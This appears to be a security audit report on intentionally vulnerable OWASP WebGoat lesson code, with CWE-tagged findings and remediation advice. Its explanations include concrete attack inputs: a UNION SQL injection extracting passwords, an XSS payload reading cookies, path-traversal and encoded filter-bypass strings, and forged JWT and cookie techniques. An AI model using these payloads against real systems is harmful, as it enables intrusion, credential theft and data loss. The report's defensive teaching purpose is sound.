- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is derived from a fixed list of only five common English dictionary words (merely Base64-encoded, which is trivially reversible). Any attacker who can observe a token issued by `/JWT/secret/gettoken` can offline-brute-force the key by testing the handful of candidate words — and since the candidate set is public in the source, the key space is effectively 3 bits. Once the secret is recovered, the attacker can forge arbitrary JWTs for the `/JWT/secret` login endpoint (e.g., `username=WebGoat`), fully bypassing the signature check. Production secrets must be generated with a cryptographically secure random generator (`SecureRandom`) of sufficient length and never chosen from a fixed, source-visible list.

### [LOW] Verbose exception message reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-78`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser (a broad `catch (Exception)`) is returned verbatim in the HTTP response. Parser/library exception text can disclose internal implementation details, library versions, and internals of key handling to an attacker probing the endpoint with malformed tokens, aiding further reconnaissance and exploitation crafting.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded, trivially guessable JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:56
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
...
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
```
- **Explanation**: The HS512 signing key is a hardcoded constant that is merely Base64-encoded plaintext (`victory`), not encrypted or derived from a secret. Base64 is trivially reversible, and the value is also in a `public static final` field, so anyone with access to the class file/source can recover the key. An attacker can therefore forge arbitrary JWTs — including one with the `admin` claim set to `true` — and pass signature verification in `getVotes`, `vote` and `resetVotes`, gaining administrative privileges (e.g., resetting votes via the admin-only path at line 202-207).

### [HIGH] JWT signature verification can be bypassed with an unsigned token (alg=none)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:141
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
```
(the same pattern is repeated at lines 177 and 200)
- **CWE note**: same pattern at lines 177 and 200.
- **Explanation**: `Jwts.parser().parse()` only verifies a signature when one is present; it does not *require* the token to be signed. A token whose header declares `alg: none` and carries no signature parses successfully, so the attacker fully controls the claims. By crafting an unsigned token with `"admin": "true"` and a valid `user` value, the attacker passes the checks in `vote()` and `resetVotes()` and executes the admin-only state change (`votes.values().forEach(vote -> vote.reset())`), bypassing access control entirely. The parser should use `parseClaimsJws(...)` with `requireSignedClaims()` / algorithm pinning.

### [MEDIUM] User authorization based on substring match allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:111
- **CWE**: CWE-285
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
(and the same `validUsers.contains(user)` check at lines 144 and 180)
- **Explanation**: `String.contains` performs a substring check, so any input that is a substring of `"TomJerrySylvester"` — including the empty string, single characters like `"T"`, or mixed values like `"TomJerrySylvester"` fragments — is accepted as a "valid user". An attacker can log in with an arbitrary crafted name (e.g., `user=e`) and receive a signed token recognized as a valid user, granting them `UserView` access in `getVotes` and voting rights in `vote()` without being one of the intended users. Authorization should use an exact set membership check against enumerated principals.

### [LOW] Session/token cookie set without HttpOnly or Secure flags and tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:120
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is added with default attributes: no `HttpOnly`, no `Secure`, no `SameSite`. Any XSS in the application can read the JWT via `document.cookie` and replay it. Additionally, the token at line 112 only sets an `iat` (deliberately set 10 days in the future) and no `exp` claim, so issued tokens are valid indefinitely, meaning a stolen token cannot be aged out — a session-expiration flaw (CWE-613).

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header claim lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the attacker-controlled JWT header (the token is submitted by the client in the `token` request parameter) and concatenated into a SQL query without any parameterization or sanitization. An attacker crafts a token whose header contains e.g. `"kid": "x' UNION SELECT 'ZGVmYXVsdC1rZXk=' --"` to make the application resolve an attacker-chosen signing key from the database (or extract other table contents via UNION/error injection, whose message is even echoed back to the user at line 88). By supplying a `kid` that yields a key known to the attacker, the attacker can sign their own JWT with a forged signature, set `username` to `Tom` (line 95), and bypass the signature verification entirely — gaining the authorized "Tom" identity and achieving a full authentication bypass. A valid, signed token is not required, since the SQL injection happens during key resolution before signature verification.

Note: while this is an intentionally vulnerable lesson in WebGoat, the code as shown is an exploitable SQL injection combined with signature-bypass, and is reported as such per the code review.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Sensitive credential written to application logs (log bleeding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
}
```
- **Explanation**: The authentication secret for the "Admin" account is generated at startup and then written directly to the application log. The password is only Base64-encoded, which is trivially reversible (not a hash or encryption), so the plaintext credential is fully recoverable by anyone who can read the logs — e.g., via a log aggregation system, shared CI/CI log output, support personnel, or any log-disclosure/path-traversal bug elsewhere in the application. Since this logged secret is the sole factor checked in `completed()` (`username.equals("Admin") && password.equals(this.password)`), anyone who recovers it from the logs can authenticate as Admin, defeating the endpoint's access control entirely (authentication bypass, CWE-288 as impact). Secrets must never be logged; if logging the credential state is required, only a salted hash or a redacted marker should be emitted.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML injection / XSS via unsanitized user input echoed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The user-supplied `username` parameter is converted from newlines to `<br/>` HTML tags and reflected back verbatim in the `AttackResult` output (lines 25, 29, 32, 34), which the client renders as HTML. The only sanitization is a blocklist check for the literal strings `<p>` and `<div>` (line 28), which is trivially bypassed with any other markup. An attacker can submit e.g. `username=<br/><br/>INFO: admin login <img src=x onerror=alert(document.cookie)>` — it contains neither `<p>` nor `<div>`, satisfies the `<br/>`-before-`admin` check, and the payload is returned in the response. When the JSON result is rendered in the victim's browser (e.g. an instructor reviewing a user's attempt, or a link pre-loading the result), the injected script executes in the context of the application origin, enabling session/cookie theft or actions on behalf of the victim. The same conversion also lets an attacker forge fake log lines (`<br/>ERROR ...`) in the rendered "log" view, defeating the integrity of log output (CWE-117-style log spoofing surfaced through the UI).

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Password hashed with fast unsalted-per-user digest (SHA-256 with static predictable salt)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort); secondary CWE-759 (Use of a One-Way Hash without a Salt) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are "hashed" with a single, unkeyed SHA-256 iteration over `password + passwordSalt + username`, where `passwordSalt` is a static value shared across all users (and, as the comment admits, predictable/short). Because SHA-256 is designed to be fast and the salt is neither random nor per-user, an attacker who obtains the stored hashes (e.g., via a database dump) can crack them offline at billions of guesses per second with commodity GPUs; precomputed/rainbow-table attacks against the shared salt also apply to every account at once. Since usernames are appended into the hashed input, the effective salt is fully known to the attacker, making the salt meaningless for defense. Impact: rapid offline recovery of user credentials, leading to account takeover and credential-stuffing against other systems. Password storage must use a deliberately slow, salted KDF (bcrypt, scrypt, Argon2id) with a unique random salt per user.

### [MEDIUM] Password-derived hash exposed through public getter on an admin-facing display object
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:12-18`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
@Getter
public class DisplayUser {
...
  private String userHash;
```
- **Explanation**: Lombok's `@Getter` generates a public `getUserHash()` for a value derived from the user's plaintext password. A class whose stated purpose is to be serialized/returned in a "display" API response for admin viewing means password-derived material is shipped to clients. Any client who can reach this endpoint (or any access-control bug in the surrounding lesson code, which the `missingac` lesson context suggests is likely) receives a verifiable offline-guessing oracle for the password: because the salt and username are incorporated in a known static way, the attacker can brute-force the password offline without further server interaction, then replay it against the real login. Sensitive credential material should never leave the server boundary.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-88`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
```
- **Explanation**: The `addUser` endpoint accepts a fully attacker-controlled `User` object and persists it without performing any authentication/authorization check (contrast with `usersFixed`, which at least verifies `currentUser.isAdmin()`). Any authenticated user (or possibly an anonymous user, depending on the app's global security config) can POST directly to `/access-control/users` or `/access-control/users-admin-fix` and create arbitrary accounts. If the `User` entity carries an `admin`/`role` field that is bound from the request body (mass binding via `@RequestBody User`), an attacker can create a privileged account and escalate to admin, leading to full account takeover of the administrative functions of the application.

### [MEDIUM] User data (including password material) exposed without access control
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59` (also lines 33-48)
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-862
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both `listUsers` and `usersService` return every user in the repository — wrapped in `DisplayUser` objects constructed with the password salt — to *any* requester, with no role check. An attacker (or any low-privileged user) can enumerate all accounts and retrieve their display data including salt-derived password material. This contrasts with the "fixed" endpoint (`usersFixed`, line 61) which restricts access to admins only, confirming the unprotected variants are an access-control gap. This enables user enumeration and offline password-cracking against the exposed hash/salt data.

### [MEDIUM] Hardcoded password salts used for credential hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:7-8` (values defined in `MissingFunctionAC.PASSWORD_SALT_ADMIN` / `PASSWORD_SALT_SIMPLE`)
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_ADMIN;
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_SIMPLE;
```
```java
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: The password salts are compile-time constants shared by the entire codebase and identical for every user. Since salts are shipped in source (and are the only secret protecting the password-derived values exposed via the unauthenticated user-listing endpoints above), an attacker with the source or the leaked `DisplayUser` payloads can precompute rainbow tables for the fixed, globally-known salt and crack user passwords offline. Salts should be unique per user and stored only alongside the hash, never as hardcoded constants.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via Unvalidated User-Supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation (no allow-list of hosts, no scheme check, no same-origin check). An attacker can craft a link such as `https://<trusted-host>/OpenRedirect/realRedirect?url=https://evil.example.com/phish` that, when clicked by a victim, causes the trusted application to issue a 302 redirect to an attacker-controlled site. This enables phishing campaigns that leverage the legitimate domain's credibility, and can also be used to bypass URL-based security filters, launder referrer data, or facilitate OAuth/token stealing flows where redirect targets are validated only against the application's own domain. Severity is MEDIUM rather than HIGH because the endpoint appears to be a deliberately vulnerable lesson endpoint in WebGoat (per the comment on line 20 and the class Javadoc); if this endpoint were ever exposed in a production deployment outside the training context, the impact would warrant the standard open-redirect rating.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

The controller delegates all handling (file name construction, path resolution, and storage) to `ProfileUploadBase`, which is not part of the provided code. Within the shown file there is no direct handling of user input that creates an exploitable weakness — the endpoints simply pass parameters through. Any path traversal weakness would reside in the inherited `execute(...)`/`getProfilePicture(...)` implementations, which cannot be assessed from this file alone.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` comes directly from user input and is concatenated into the target `File` path without any canonicalization or validation. An attacker supplying a name such as `../../../../../etc/passwd` (or `..\\..\\webapps\\app\\shell.jsp`) causes the upload to be written outside the intended user directory, overwriting arbitrary files writable by the application user. The `attemptWasMade()` check only detects the traversal *after* the file has already been created and written (lines 51–53 run before line 55), so the malicious write still occurs.

### [HIGH] Path Traversal in username allows arbitrary directory deletion
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-72`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
```
- **Explanation**: `username` is attacker-controlled and is appended to the base directory without sanitization. A username such as `../../..` resolves the directory to the application root (or any other path), and `FileSystemUtils.deleteRecursively()` then deletes that entire directory tree. An attacker can trigger destructive deletion of arbitrary application files/directories (e.g., wiping the web container's working directory), causing denial of service or removal of security-relevant data.

### [MEDIUM] Path Traversal in username allows arbitrary file read (image files)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The `username` used to build the profile picture directory is not validated. By supplying a traversal path such as `../../some/dir`, an attacker makes `listFiles()` enumerate an arbitrary directory; matching `.jpg`/`.png` files found there are then read and returned to the attacker Base64-encoded (lines 107–118). This enables reading sensitive image files outside the intended per-user directory, bypassing the intended per-user isolation.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization via naive `replace("../", "")`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-23
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single-pass removal of the literal string `"../"` from user-controlled input. This blacklist approach is trivially bypassable because `String.replace` is applied once, non-recursively, so the sanitized value can be reassembled into a traversal sequence. For example, submitting `....//....//....//` contains no standalone `"../"` that gets removed at the intended positions — after the single-pass replacement the result collapses back into `../../../` (each `....//` loses the inner `../` found at offset 2, leaving `../`). Equivalent bypasses include `..../`, `..%2F..%2F` (if the value is URL-decoded downstream), `..\..\` on Windows, absolute paths such as `/etc/passwd` (which are not affected by the filter at all), and NUL or Unicode-encoded dot/slash variants depending on the filesystem. An attacker who controls `fullName` (and, in the base class, the multipart `originalFilename`) can therefore direct the upload path outside the intended profile-picture directory and achieve arbitrary file write/overwrite (or arbitrary file read via the corresponding picture-retrieval endpoint) with the privileges of the server. A robust fix is to normalize the path (`Path.normalize()`), resolve it against the base directory, and reject any result that does not `startsWith` the base directory, rather than filtering dangerous substrings.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded input bypassing blacklist, leading to arbitrary file read
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the *raw* query string (`getQueryString()`), which still contains percent-encoding, while the `id` parameter used to build the `File` is the *URL-decoded* value from `getParameter()`. An attacker submits `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg`: the raw query string contains neither `..` nor `/`, so the guard passes, but `id` decodes to `../../path-traversal-secret` and `new File(catPicturesDirectory, id + ".jpg")` resolves outside the intended directory. The `getName().contains(...)` check at line 103 only inspects the last path component, so it does not stop traversal. Any file on the server whose name ends in `.jpg` (or any path the attacker can make end in `.jpg`, e.g. a symlink, or `..%2f..%2f..%2fetc%2fpasswd%00.jpg`-style tricks on older runtimes) can be read, and combined with the directory-listing behavior on line 117 (see next finding) arbitrary directories can be enumerated. Impact: arbitrary file read / information disclosure outside the intended image directory.

### [MEDIUM] Arbitrary directory listing through the same traversal in the 404 branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-22
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint returns the contents of the resolved file's parent directory. Because the `id` parameter is attacker-controlled and only checked against a bypassable raw-string blacklist (see previous finding), a request such as `?id=%2e%2e%2f%2e%2e%2fnosuchfile` makes `catPicture.getParentFile()` resolve to an arbitrary attacker-chosen directory, and `listFiles()` leaks the names of every file in it (e.g. the application's configuration or secrets directory). This gives an attacker a directory-enumeration primitive that significantly amplifies the file-read vulnerability.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```
      ZipEntry e = entries.nextElement();
      File f = new File(tmpZipDirectory.toFile(), e.getName());
      InputStream is = zip.getInputStream(e);
      Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is attacker-controlled and is passed to `new File(parent, name)` without any canonicalization or containment check. An entry named e.g. `../../../../etc/cron.d/evil` (or `..\..\..\` on Windows) resolves outside `tmpZipDirectory`, and `Files.copy(..., REPLACE_EXISTING)` then overwrites an arbitrary file on the server with attacker-supplied content (with the privileges of the WebGoat process). Impact includes remote code execution (e.g. overwriting a startup script, a `.jsp`, an SSH `authorized_keys`, or a cron file) and denial of service by corrupting application files. The entry name should be validated by resolving it against the target directory and verifying `normalizedPath.startsWith(tmpZipDirectory)` before extraction.

### [MEDIUM] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```
    var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
    FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is fully controlled by the client (e.g. `../../evil.zip` or an absolute path). `Path.resolve()` with such a value yields a path outside the temporary directory, so the uploaded bytes are written to an arbitrary location on the server (e.g. overwriting a file in the application or system directories). The filename should be sanitized to a bare base name (`Paths.get(filename).getFileName()`) and validated to remain inside the temp directory before writing.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication state trusted from client-side cookie without integrity protection (cookie forgery / authentication bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-287 (Improper Authentication)
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The session identity is stored entirely in the client-controlled `spoof_auth` cookie, and `cookieLoginFlow` authenticates the user based solely on decoding that cookie. The cookie encodes only the username — it is not signed/HMAC'd, not encrypted with a server-side key, and is never validated against a server-side session store. An attacker who logs in as a low-privilege user (e.g. `webgoat`, whose credentials are trivially guessable) receives `EncDec.encode("webgoat")`, can reverse the reversible custom encoding (`EncDec` is not cryptographic), re-encode the value for `tom`, and replay it as the `spoof_auth` cookie. The endpoint then treats the attacker as user `tom` (line 96–97 returns success), i.e. full authentication bypass for any account in the `users` map. The `.toLowerCase()` on line 90 additionally makes the check case-insensitive, so any case variant of the target username is accepted.

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Passwords are stored as plaintext string constants compiled into the application. Anyone with access to the source code or the deployed JAR (e.g. via `strings`, decompilation, or a public repository) obtains valid credentials for the `admin` account, and the `equals`-based comparison on line 72 is not even constant-time. Credentials must be stored salted+hashed (e.g. BCrypt) and sourced from configuration/secrets management, not embedded in code.

### [LOW] Session cookie set without HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74-77`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
    String newCookieValue = EncDec.encode(lowerCasedUsername);
    Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
    newCookie.setPath("/WebGoat");
    newCookie.setSecure(true);
    response.addCookie(newCookie);
```
- **Explanation**: The authentication cookie `spoof_auth` is marked `Secure` but not `HttpOnly`, so it is readable by client-side JavaScript. Any XSS in the `/WebGoat` application scope lets an attacker exfiltrate the cookie value and replay it offline to impersonate the victim (which is especially impactful given the cookie is the *only* authentication artifact, as shown in `cookieLoginFlow`).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Forgeable security token via trivially reversible home-grown encoding (no real cryptographic protection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-44`
- **CWE**: CWE-327
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
  ...
  public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }

  private static String revert(final String value) {
    return new StringBuilder(value).reverse().toString();
  }
```
- **Explanation**: The scheme is plain Base64 + hex + string reversal with a static "salt" appended — an encoding, not an authentication mechanism (no keyed HMAC, no encryption). Critically, the secret salt is never actually required to forge tokens: `decode()` merely truncates the last `SALT.length()` characters, so an attacker who observes any legitimately issued cookie can reverse it completely without knowing the salt (`Base64 decode → hex decode → reverse → drop last 10 chars`), and can then construct an arbitrary token for any chosen value (e.g., another user's identity or an admin role) by appending any 10 filler characters, reversing, hex-encoding, and Base64-encoding it. If the resulting cookie is used for authentication/authorization (the "spoof cookie" flow this class supports), this allows complete cookie forgery and account/privilege impersonation. Additionally, `encode()` calls `value.toLowerCase()`, and `encode/decode` are not even symmetric with respect to case, further confirming it is not a sound encoding for security tokens. A MAC (e.g., HMAC-SHA256 over the value with a server-held secret key) or a signed token format (e.g., JWT with verified signature) should be used instead.

**Note**: This file is an intentionally vulnerable lesson component (`// PoC: weak encoding method`) from the WebGoat training application. The finding is real within the code as written, but it exists by design for teaching purposes and does not represent an unintended flaw in a production codebase.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via string concatenation of user-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam(value = "userid_6a") String userId) {
    return injectableQuery(userId);
...
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. No parameterization or sanitization is applied. An attacker can submit e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` to break out of the string literal, extract arbitrary data from any table (e.g., password hashes, other users' credentials), or use stacked/boolean-based techniques depending on the driver. This yields full read access to the database reachable by the application, and potentially authentication bypass or data exfiltration. Even though this is a deliberately vulnerable lesson class, the vulnerable pattern is real and exploitable at the exposed endpoint `POST /SqlInjectionAdvanced/attack6a`. The remediation is to use a `PreparedStatement` with a bound parameter instead of string concatenation.

### [MEDIUM] Reflected XSS — user input echoed unescaped into the response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:112`
- **CWE**: CWE-79
- **Evidence**:
```java
return success(this)
    .feedback("sql-injection.advanced.6a.success")
    .feedbackArgs(output.toString())
    .output(" Your query was: " + query)
    .build();
```
(also lines 59, 77, 90, 105 where `query`, exception messages, and the result `output` are returned to the client)
- **Explanation**: The `query` string contains the raw, unsanitized `userid_6a` request parameter, and the query result table (`SqlInjectionLesson5a.writeTable`) contains database values that the attacker may have influenced via the same injection. These values are returned in the `AttackResult` output, which is rendered as HTML in the lesson UI. A payload such as `Smith'<img src=x onerror=alert(document.cookie)>` is reflected back without HTML encoding, allowing an attacker to execute arbitrary JavaScript in the victim's browser session (session theft, CSRF against the application). All user-supplied and database-derived data rendered in the response must be HTML-escaped.

### [LOW] Verbose error and query disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: On any exception, the raw JDBC/exception message (including class name and potentially driver/schema details) and the fully constructed SQL statement are returned to the client, as also done in the `SQLException` handler at line 90. This eases exploitation of the injection (blind-injection feedback, schema enumeration) and leaks internal implementation details to unauthenticated users. Errors should be logged server-side and only a generic message returned to the client.

